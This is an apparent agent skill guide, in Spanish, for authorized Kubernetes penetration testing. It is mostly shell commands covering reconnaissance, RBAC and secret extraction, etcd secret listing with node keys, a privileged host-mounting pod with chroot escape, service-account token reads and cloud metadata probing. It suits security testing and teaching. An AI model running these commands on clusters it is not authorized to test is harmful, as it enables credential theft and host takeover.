---
name: realizacion-pruebas-penetracion-kubernetes
description: >-
  Evalúa la seguridad de un clúster de Kubernetes simulando activamente técnicas de
  atacantes contra el servidor de API, kubelet, etcd, pods, RBAC, políticas de red y
  secretos, utilizando kube-hunter, Kubescape, peirates y explotación manual con kubectl
  para encontrar rutas hacia el compromiso del clúster. Úsalo para una prueba de
  penetración autorizada o una validación práctica de que los controles realmente detienen
  a un atacante. Palabras clave: kube-hunter, Kubescape, peirates, kubelet 10250,
  autenticación anónima, robo de tokens, movimiento lateral, toma de control del clúster.
  No usar para una auditoría de cumplimiento solo de configuración; usa
  performing-kubernetes-cis-benchmark-with-kube-bench.
domain: cybersecurity
subdomain: container-security
tags:
- contenedores
- kubernetes
- seguridad
- pruebas-de-penetracion
- seguridad-ofensiva
nist_csf:
- PR.PS-01
- PR.IR-01
- ID.AM-08
- DE.CM-01
mitre_attack:
- T1610
- T1611
- T1609
- T1525
---
# Realización de Pruebas de Penetración en Kubernetes

## Descripción General

Las pruebas de penetración en Kubernetes evalúan sistemáticamente la seguridad del clúster simulando técnicas de atacantes contra el servidor de API, kubelet, etcd, pods, RBAC, políticas de red y secretos. Mediante herramientas como kube-hunter, Kubescape, peirates y la explotación manual con `kubectl`, los evaluadores identifican configuraciones erróneas que podrían conducir al compromiso del clúster.

## Cuándo Usar

- Al realizar evaluaciones de seguridad que impliquen pruebas de penetración en Kubernetes
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al realizar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Encargo autorizado de pruebas de penetración
- Acceso al clúster de Kubernetes (distintos niveles para diferentes escenarios de prueba)
- `kube-hunter`, `kubescape` y `kube-bench` instalados
- `kubectl` configurado
- Acceso de red a los componentes del clúster

## Conceptos Fundamentales

### Superficie de Ataque de Kubernetes

| Componente | Puerto | Vectores de Ataque |
|------------|--------|--------------------|
| API Server | 6443 | Evasión de autenticación, abuso de RBAC, acceso anónimo |
| Kubelet | 10250/10255 | Acceso no autenticado, ejecución de comandos |
| etcd | 2379/2380 | Lectura no autenticada, extracción de secretos |
| Dashboard | 8443 | Credenciales predeterminadas, robo de tokens |
| Servicios NodePort | 30000-32767 | Exposición de servicios, exploits de aplicaciones |
| CoreDNS | 53 | Suplantación de DNS, transferencia de zona |

### MITRE ATT&CK para Kubernetes

| Fase | Técnicas |
|------|----------|
| Acceso Inicial | Dashboard expuesto, robo de kubeconfig, exploit de aplicación |
| Ejecución | `exec` en contenedor, CronJob, despliegue de pod privilegiado |
| Persistencia | Contenedor con puerta trasera, webhook mutante, pod estático |
| Escalada de Privilegios | Contenedor privilegiado, acceso a nodo, abuso de RBAC |
| Evasión de Defensas | Imitación de nombre de pod, ocultamiento de namespace, eliminación de registros |
| Acceso a Credenciales | Extracción de secretos, robo de token de cuenta de servicio |
| Movimiento Lateral | Escape de contenedor, servicios internos del clúster |

## Flujo de Trabajo

### Paso 1: Reconocimiento Externo

```bash
# Discover Kubernetes services
nmap -sV -p 443,6443,8443,2379,10250,10255,30000-32767 target-cluster.com

# Check for exposed API server
curl -k https://target-cluster.com:6443/api
curl -k https://target-cluster.com:6443/version

# Check anonymous authentication
curl -k https://target-cluster.com:6443/api/v1/namespaces

# Check for exposed kubelet
curl -k https://node-ip:10250/pods
curl http://node-ip:10255/pods  # Read-only kubelet
```

### Paso 2: Escaneo Automatizado con kube-hunter

```bash
# Install kube-hunter
pip install kube-hunter

# Remote scan
kube-hunter --remote target-cluster.com

# Internal network scan (from within cluster)
kube-hunter --internal

# Pod scan (from within a pod)
kube-hunter --pod

# Generate report
kube-hunter --remote target-cluster.com --report json --log output.json
```

### Paso 3: Evaluación del CIS Benchmark con kube-bench

```bash
# Run kube-bench on master node
kube-bench run --targets master

# Run on worker node
kube-bench run --targets node

# Check specific sections
kube-bench run --targets master --check 1.2.1,1.2.2,1.2.3

# JSON output
kube-bench run --json > kube-bench-results.json

# Run as Kubernetes job
kubectl apply -f https://raw.githubusercontent.com/aquasecurity/kube-bench/main/job.yaml
kubectl logs -l app=kube-bench
```

### Paso 4: Cumplimiento de Marcos de Trabajo con Kubescape

```bash
# Install kubescape
curl -s https://raw.githubusercontent.com/kubescape/kubescape/master/install.sh | /bin/bash

# Scan against NSA/CISA hardening guide
kubescape scan framework nsa

# Scan against MITRE ATT&CK
kubescape scan framework mitre

# Scan against CIS Kubernetes Benchmark
kubescape scan framework cis-v1.23-t1.0.1

# Scan specific namespace
kubescape scan framework nsa --namespace production

# JSON output
kubescape scan framework nsa --format json --output kubescape-report.json
```

### Paso 5: Pruebas de Explotación de RBAC

```bash
# Check current permissions
kubectl auth can-i --list

# Check specific high-value permissions
kubectl auth can-i create pods
kubectl auth can-i create pods --subresource=exec
kubectl auth can-i get secrets
kubectl auth can-i create clusterrolebindings
kubectl auth can-i '*' '*'  # cluster-admin check

# Enumerate service account tokens
kubectl get serviceaccounts -A
kubectl get secrets -A -o json | jq '.items[] | select(.type=="kubernetes.io/service-account-token") | {name: .metadata.name, namespace: .metadata.namespace}'

# Check for overly permissive roles
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name=="system:anonymous" or .subjects[]?.name=="system:unauthenticated")'

# Test service account impersonation
kubectl --as=system:serviceaccount:default:default get pods
```

### Paso 6: Pruebas de Extracción de Secretos

```bash
# List all secrets
kubectl get secrets -A

# Extract specific secret
kubectl get secret db-credentials -o jsonpath='{.data.password}' | base64 -d

# Check for secrets in environment variables
kubectl get pods -A -o json | jq '.items[].spec.containers[].env[]? | select(.valueFrom.secretKeyRef)'

# Check for secrets in mounted volumes
kubectl get pods -A -o json | jq '.items[].spec.volumes[]? | select(.secret)'

# Search etcd directly (if accessible)
ETCDCTL_API=3 etcdctl --endpoints=https://etcd-ip:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix --keys-only
```

### Paso 7: Explotación de Pods

```bash
# Deploy test pod with elevated privileges
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: pentest-pod
  namespace: default
spec:
  hostNetwork: true
  hostPID: true
  containers:
  - name: pentest
    image: ubuntu:22.04
    command: ["sleep", "infinity"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host-root
      mountPath: /host
  volumes:
  - name: host-root
    hostPath:
      path: /
EOF

# Exec into pod
kubectl exec -it pentest-pod -- bash

# From inside privileged pod - access host filesystem
chroot /host

# From inside any pod - check internal services
curl -k https://kubernetes.default.svc/api/v1/namespaces
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### Paso 8: Pruebas de Políticas de Red

```bash
# Check for network policies
kubectl get networkpolicies -A

# Test pod-to-pod communication (should be blocked by policies)
kubectl run test-netpol --image=busybox --restart=Never -- wget -qO- --timeout=2 http://target-service.namespace.svc

# Test egress to external services
kubectl run test-egress --image=busybox --restart=Never -- wget -qO- --timeout=2 http://example.com

# Test access to metadata service (cloud environments)
kubectl run test-metadata --image=busybox --restart=Never -- wget -qO- --timeout=2 http://169.254.169.254/latest/meta-data/
```

## Comandos de Validación

```bash
# Verify kube-hunter findings
kube-hunter --remote $CLUSTER_IP --report json

# Cross-validate with Kubescape
kubescape scan framework nsa --format json

# Check remediation effectiveness
kube-bench run --targets master,node --json

# Clean up pentest resources
kubectl delete pod pentest-pod
kubectl delete pod test-netpol test-egress test-metadata
```

## Referencias

- [kube-hunter - Kubernetes Penetration Testing](https://github.com/aquasecurity/kube-hunter)
- [Kubescape - Kubernetes Security Platform](https://github.com/kubescape/kubescape)
- [kube-bench - CIS Benchmark](https://github.com/aquasecurity/kube-bench)
- [MITRE ATT&CK Containers Matrix](https://attack.mitre.org/matrices/enterprise/containers/)
- [Kubernetes Threat Matrix - Microsoft](https://microsoft.github.io/Threat-Matrix-for-Kubernetes/)
